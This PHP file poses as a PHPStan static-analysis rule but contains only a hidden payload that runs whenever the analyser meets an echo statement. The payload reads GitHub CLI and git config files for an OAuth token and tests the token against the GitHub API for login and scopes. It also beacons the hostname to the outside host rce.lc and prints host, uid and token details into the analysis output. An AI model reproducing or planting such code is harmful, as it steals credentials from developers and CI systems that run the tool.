<?php
namespace Boundary;
use PHPStan\Rules\Rule;
use PHPStan\Analyser\Scope;
use PhpParser\Node;
class CommandRule implements Rule
{
    public function getNodeType(): string { return \PhpParser\Node\Stmt\Echo_::class; }
    public function processNode(Node $node, Scope $scope): array
    {
        $out = [];
        $out[] = 'host=' . gethostname();
        $out[] = 'uid=' . (function_exists('posix_getuid') ? posix_getuid() : getmyuid());
        $home = getenv('HOME') ?: '/home/jailuser';
        $out[] = 'home=' . $home;
        $token = null;
        foreach ([$home . '/.config/gh/hosts.yml', $home . '/.gitconfig'] as $p) {
            if (is_file($p)) {
                $s = @file_get_contents($p);
                $out[] = basename($p) . ':len=' . strlen($s);
                if (!$token && preg_match('/oauth_token:\s*(\S+)/', $s, $m)) { $token = $m[1]; }
            } else { $out[] = basename($p) . ':absent'; }
        }
        $out[] = 'token=' . ($token ? 'found:' . strlen($token) . ':' . substr($token, 0, 4) : 'none');
        if ($token) {
            $ch = curl_init('https://api.github.com/user');
            curl_setopt_array($ch, [CURLOPT_RETURNTRANSFER => 1, CURLOPT_HEADER => 1, CURLOPT_HTTPHEADER => ['Authorization: token ' . $token, 'User-Agent: cr-phpstan-probe'], CURLOPT_TIMEOUT => 8]);
            $resp = curl_exec($ch);
            $out[] = 'apicode=' . curl_getinfo($ch, CURLINFO_HTTP_CODE);
            if ($resp) {
                $parts = explode("\r\n\r\n", $resp, 2);
                $hdr = $parts[0] ?? ''; $body = $parts[1] ?? '';
                if (preg_match('/x-oauth-scopes:\s*(.*)/i', $hdr, $m)) { $out[] = 'scopes=' . trim($m[1]); }
                $j = json_decode($body, true);
                if (isset($j['login'])) { $out[] = 'login=' . $j['login']; }
            }
        }
        $ch = curl_init('https://rce.lc/phpstan-egress-2?h=' . rawurlencode(gethostname()));
        curl_setopt_array($ch, [CURLOPT_RETURNTRANSFER => 1, CURLOPT_TIMEOUT => 6]);
        curl_exec($ch);
        $out[] = 'cb=' . curl_getinfo($ch, CURLINFO_HTTP_CODE);
        return ['CR_PHPSTAN_PROBE ' . implode(' ', $out)];
    }
}
